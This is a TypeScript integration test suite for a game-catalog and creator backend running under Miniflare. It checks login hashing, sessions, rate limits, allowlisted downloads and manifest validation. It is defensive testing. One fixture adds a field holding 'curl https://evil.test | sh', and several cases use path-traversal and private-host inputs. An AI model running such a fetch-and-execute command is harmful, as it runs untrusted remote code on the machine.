import { after, before, beforeEach, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { createHash, createHmac, randomBytes } from 'node:crypto';
import { readFile } from 'node:fs/promises';
import { fileURLToPath } from 'node:url';
import { dirname, resolve } from 'node:path';
import { Miniflare, convertV4MiniflareOptions } from 'miniflare';
import { appRelease } from '../src/release';
import { releaseFiles } from '../src/site';

const backendRoot = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const username = 'creator-test';
const password = randomBytes(32).toString('base64url');
const pepper = randomBytes(48).toString('base64url');
const passwordHash = createHmac('sha256', pepper).update(`creator-password\0${username}\0${password}`).digest('hex');
let mf: Miniflare;
let db: Awaited<ReturnType<Miniflare['getD1Database']>>;
let releases: Awaited<ReturnType<Miniflare['getR2Bucket']>>;
const base = 'https://catalog.example.test';

function manifest(id = 'karting-fixture'): Record<string, unknown> {
  return {
    schemaVersion: 1, id, title: 'Karting fixture', description: 'Test metadata only', version: '1.0.0',
    engine: 'unity-mono', coverUrl: '', websiteUrl: 'https://example.test/game',
    gameArchive: { url: 'https://downloads.example.test/game.zip', sha256: 'A'.repeat(64), destination: '', maximumBytes: 1048576 },
    executablePath: 'Game.exe', executableSha256: 'B'.repeat(64), adapterId: 'karting-adapter',
    integrationPackages: [{ url: 'https://downloads.example.test/loader.zip', sha256: 'C'.repeat(64), destination: '', maximumBytes: 1048576 }],
    compatibility: 'supported', compatibilityNotes: 'Fixture only',
  };
}
async function request(path: string, method = 'GET', value?: unknown, token?: string, headers: Record<string, string> = {}): Promise<Response> {
  return mf.dispatchFetch(base + path, {
    method,
    headers: {
      ...(value === undefined ? {} : { 'Content-Type': 'application/json' }),
      ...(token ? { Authorization: `Bearer ${token}` } : {}), ...headers,
    },
    ...(value === undefined ? {} : { body: typeof value === 'string' ? value : JSON.stringify(value) }),
  });
}
async function login(): Promise<string> {
  const response = await request('/v1/creator/login', 'POST', { username, password });
  assert.equal(response.status, 200, await response.clone().text());
  const data = await response.json() as { token: string; expiresAt: string };
  assert.match(data.token, /^[A-Za-z0-9_-]{43}$/);
  assert.ok(Date.parse(data.expiresAt) > Date.now());
  return data.token;
}

before(async () => {
  mf = new Miniflare(convertV4MiniflareOptions({
    scriptPath: resolve(backendRoot, 'dist/index.js'), modules: true,
    compatibilityDate: '2026-11-01',
    d1Databases: { DB: 'catalog-test' },
    r2Buckets: { RELEASES: 'releases-test' },
    bindings: { CREATOR_USERNAME: username, CREATOR_PASSWORD_HASH: passwordHash, AUTH_PEPPER: pepper },
  }));
  db = await mf.getD1Database('DB');
  releases = await mf.getR2Bucket('RELEASES');
  if (appRelease.downloadUrl) await releases.put(releaseFiles[0], 'setup fixture');
  const migration = await readFile(resolve(backendRoot, 'migrations/0001_catalog.sql'), 'utf8');
  for (const statement of migration.split(';').map(s => s.trim()).filter(Boolean)) await db.prepare(statement).run();
});
after(async () => { if (mf) await mf.dispose(); });
beforeEach(async () => {
  await db.batch([db.prepare('DELETE FROM games'), db.prepare('DELETE FROM creator_sessions'), db.prepare('DELETE FROM auth_attempts')]);
});

describe('catalog and creator integration with real Miniflare D1', () => {
  it('publishes only checked-in app release metadata through a read-only public route', async () => {
    const response = await request('/v1/app-release');
    assert.equal(response.status, 200);
    assert.deepEqual(await response.json(), appRelease);
    assert.equal(response.headers.get('cache-control'), 'no-store');
    assert.equal(response.headers.get('content-type'), 'application/json; charset=utf-8');
    for (const method of ['POST', 'PUT', 'DELETE']) {
      assert.equal((await request('/v1/app-release', method, {})).status, 404);
    }
  });

  it('serves a release landing page with honest publication state and no private values', async () => {
    const response = await request('/');
    assert.equal(response.status, 200);
    assert.match(response.headers.get('content-type') || '', /^text\/html/);
    assert.match(response.headers.get('content-security-policy') || '', /script-src|default-src/);
    const html = await response.text();
    assert.match(html, /VR AI Director/);
    assert.match(html, /Windows testing build|Windows studio · testing build/);
    assert.match(html, /1280 × 720/);
    assert.match(html, /NVIDIA, AMD, and Intel/);
    assert.match(html, /Windows Karting build/);
    assert.match(html, /Studio illustration · not live footage/);
    assert.match(html, /Unsigned testing build/);
    assert.match(html, /Hardware H\.264 encoding requires/);
    assert.equal(html.includes(password), false);
    assert.equal(html.includes(pepper), false);
    assert.equal(html.includes(passwordHash), false);
    assert.equal(html.includes('DETECTOR'), false);
    assert.match(html, new RegExp(`<title>VR AI Director ${appRelease.version.replaceAll('.', '\\.')}`));
    if (appRelease.downloadUrl) assert.match(html, new RegExp(`Download VR AI Director ${appRelease.version.replaceAll('.', '\\.')}`));
    else {
      assert.match(html, /Download publishing soon/);
      assert.equal(html.includes('href="/downloads/VR-AI-Director-Setup-0.2.0.exe"'), false);
    }
  });

  it('streams only allowlisted R2 release files with HEAD, ranges and safe cache headers', async () => {
    await releases.put('SHA256SUMS', 'abcdef\n');
    await releases.put('private-secret.txt', 'do not expose');
    try {
      const full = await request('/downloads/SHA256SUMS');
      assert.equal(full.status, 200);
      assert.equal(await full.text(), 'abcdef\n');
      assert.equal(full.headers.get('content-type'), 'text/plain; charset=utf-8');
      assert.match(full.headers.get('etag') || '', /^".*"$/);
      assert.match(full.headers.get('content-disposition') || '', /attachment/);

      const head = await request('/downloads/SHA256SUMS', 'HEAD');
      assert.equal(head.status, 200);
      assert.equal(head.headers.get('content-length'), '7');
      assert.equal(await head.text(), '');

      const partial = await request('/downloads/SHA256SUMS', 'GET', undefined, undefined, { Range: 'bytes=2-4' });
      assert.equal(partial.status, 206);
      assert.equal(partial.headers.get('content-range'), 'bytes 2-4/7');
      assert.equal(await partial.text(), 'cde');

      const invalid = await request('/downloads/SHA256SUMS', 'GET', undefined, undefined, { Range: 'bytes=99-100' });
      assert.equal(invalid.status, 416);
      assert.equal(invalid.headers.get('content-range'), 'bytes */7');

      const missing = await request('/downloads/VR-AI-Director-Source-0.1.9.zip');
      assert.equal(missing.status, 404);
      assert.equal(missing.headers.get('cache-control'), 'no-store');
      assert.equal((await request('/downloads/private-secret.txt')).status, 404);
      assert.equal((await request('/downloads/%2e%2e/private-secret.txt')).status, 404);
      assert.equal((await request('/downloads/SHA256SUMS?key=private-secret.txt')).status, 404);
      assert.equal((await request('/downloads/SHA256SUMS', 'POST')).status, 405);
    } finally {
      await releases.delete(['SHA256SUMS', 'private-secret.txt']);
    }
  });

  it('applies schema migration and returns an empty catalog', async () => {
    const schema = await db.prepare("SELECT name FROM sqlite_master WHERE type='table' ORDER BY name").all<{ name: string }>();
    assert.deepEqual(schema.results.map(r => r.name), ['auth_attempts', 'creator_sessions', 'games', 'sqlite_sequence'].filter(x => schema.results.some(r => r.name === x)));
    const response = await request('/v1/catalog');
    assert.equal(response.status, 200);
    assert.deepEqual(await response.json(), { games: [] });
    assert.equal(response.headers.get('cache-control'), 'no-store');
  });

  it('sends Steam entries only to apps that ask for them', async () => {
    const steamGames = JSON.parse(await readFile(resolve(backendRoot, 'catalog/steam-games.json'), 'utf8')) as { id: string }[];
    await db.prepare('INSERT INTO games(id,manifest,created_at) VALUES(?,?,1)').bind(steamGames[0].id, JSON.stringify(steamGames[0])).run();
    assert.deepEqual(await (await request('/v1/catalog')).json(), { games: [] });
    const current = await (await request('/v1/catalog?features=steam')).json() as { games: { id: string }[] };
    assert.deepEqual(current.games.map(g => g.id), [steamGames[0].id]);
  });

  it('rejects unauthorized add', async () => {
    assert.equal((await request('/v1/creator/games', 'POST', manifest())).status, 401);
    assert.deepEqual(await (await request('/v1/catalog')).json(), { games: [] });
  });

  it('verifies the provisioned HMAC password and stores only a token hash', async () => {
    assert.equal((await request('/v1/creator/login', 'POST', { username, password: 'wrong' })).status, 401);
    const token = await login();
    const rows = await db.prepare('SELECT token_hash, expires_at FROM creator_sessions').all<{ token_hash: string; expires_at: number }>();
    assert.equal(rows.results.length, 1);
    assert.equal(rows.results[0].token_hash, createHash('sha256').update(token).digest('hex'));
    assert.notEqual(rows.results[0].token_hash, token);
    assert.ok(rows.results[0].expires_at > Math.floor(Date.now()/1000));
  });

  it('adds a validated manifest with normalized hashes and no extra fields', async () => {
    const token = await login();
    const input = { ...manifest(), arbitraryScript: 'curl https://evil.test | sh' };
    const response = await request('/v1/creator/games', 'POST', input, token);
    assert.equal(response.status, 201, await response.clone().text());
    const catalog = await (await request('/v1/catalog')).json() as { games: Record<string, any>[] };
    assert.equal(catalog.games.length, 1);
    assert.equal(catalog.games[0].id, 'karting-fixture');
    assert.equal(catalog.games[0].gameArchive.sha256, 'a'.repeat(64));
    assert.equal(catalog.games[0].executableSha256, 'b'.repeat(64));
    assert.equal(catalog.games[0].arbitraryScript, undefined);
  });

  it('rejects duplicate IDs without overwriting the first record', async () => {
    const token = await login();
    assert.equal((await request('/v1/creator/games', 'POST', manifest(), token)).status, 201);
    assert.equal((await request('/v1/creator/games', 'POST', { ...manifest(), title: 'Poisoned title' }, token)).status, 409);
    const catalog = await (await request('/v1/catalog')).json() as { games: { title: string }[] };
    assert.equal(catalog.games.length, 1);
    assert.equal(catalog.games[0].title, 'Karting fixture');
  });

  it('rejects unsafe paths, URL schemes, private hosts and missing supported integration', async () => {
    const token = await login();
    const cases = [
      { executablePath: '../Game.exe' },
      { executablePath: 'C:\\Games\\Game.exe' },
      { executablePath: 'CON.exe' },
      { gameArchive: { ...(manifest().gameArchive as object), url: 'http://example.test/game.zip' } },
      { gameArchive: { ...(manifest().gameArchive as object), url: 'https://127.0.0.1/game.zip' } },
      { gameArchive: { ...(manifest().gameArchive as object), url: 'https://foo.local./game.zip' } },
      { gameArchive: { ...(manifest().gameArchive as object), maximumBytes: 8 * 1024 ** 3 + 1 } },
      { integrationPackages: [{ ...(manifest().integrationPackages as any[])[0], destination: '../outside' }] },
      { integrationPackages: [] },
      { engine: 'unity-il2cpp' },
      { adapterId: 'generic' },
      { version: '1/2' },
    ];
    for (const variant of cases) {
      const response = await request('/v1/creator/games', 'POST', { ...manifest(), ...variant }, token);
      assert.equal(response.status, 400, JSON.stringify(variant));
    }
    assert.deepEqual(await (await request('/v1/catalog')).json(), { games: [] });
  });

  it('revokes a session on logout', async () => {
    const token = await login();
    assert.equal((await request('/v1/creator/logout', 'POST', undefined, token)).status, 204);
    assert.equal((await request('/v1/creator/games', 'POST', manifest(), token)).status, 401);
    const rows = await db.prepare('SELECT COUNT(*) AS count FROM creator_sessions').first<{ count: number }>();
    assert.equal(rows?.count, 0);
  });

  it('rejects expired sessions', async () => {
    const token = await login();
    await db.prepare('UPDATE creator_sessions SET expires_at = 0').run();
    assert.equal((await request('/v1/creator/games', 'POST', manifest(), token)).status, 401);
  });

  it('limits the sixth login attempt from one IP', async () => {
    for (let i = 0; i < 5; i++) {
      assert.equal((await request('/v1/creator/login', 'POST', { username, password: 'wrong' }, undefined, { 'CF-Connecting-IP': '203.0.113.9' })).status, 401);
    }
    const sixth = await request('/v1/creator/login', 'POST', { username, password }, undefined, { 'CF-Connecting-IP': '203.0.113.9' });
    assert.equal(sixth.status, 429);
    assert.equal(sixth.headers.get('retry-after'), '900');
  });

  it('enforces JSON content type and 32 KiB body limit', async () => {
    const token = await login();
    assert.equal((await request('/v1/creator/games', 'POST', manifest(), token, { 'Content-Type': 'text/plain' })).status, 415);
    assert.equal((await request('/v1/creator/games', 'POST', manifest(), token, { 'Content-Type': 'application/jsonx' })).status, 415);
    const huge = 'X'.repeat(33_000);
    assert.equal((await request('/v1/creator/games', 'POST', huge, token)).status, 413);
  });

  it('has no edit, delete, registration or bootstrap routes', async () => {
    const token = await login();
    assert.equal((await request('/v1/creator/games', 'POST', manifest(), token)).status, 201);
    for (const [path, method] of [['/v1/creator/games/karting-fixture','PUT'], ['/v1/creator/games/karting-fixture','DELETE'], ['/v1/creator/register','POST'], ['/v1/creator/bootstrap','POST']] as const) {
      assert.equal((await request(path, method, method === 'POST' ? {} : undefined, token)).status, 404);
    }
    const catalog = await (await request('/v1/catalog')).json() as { games: { id: string }[] };
    assert.deepEqual(catalog.games.map(g => g.id), ['karting-fixture']);
  });
});
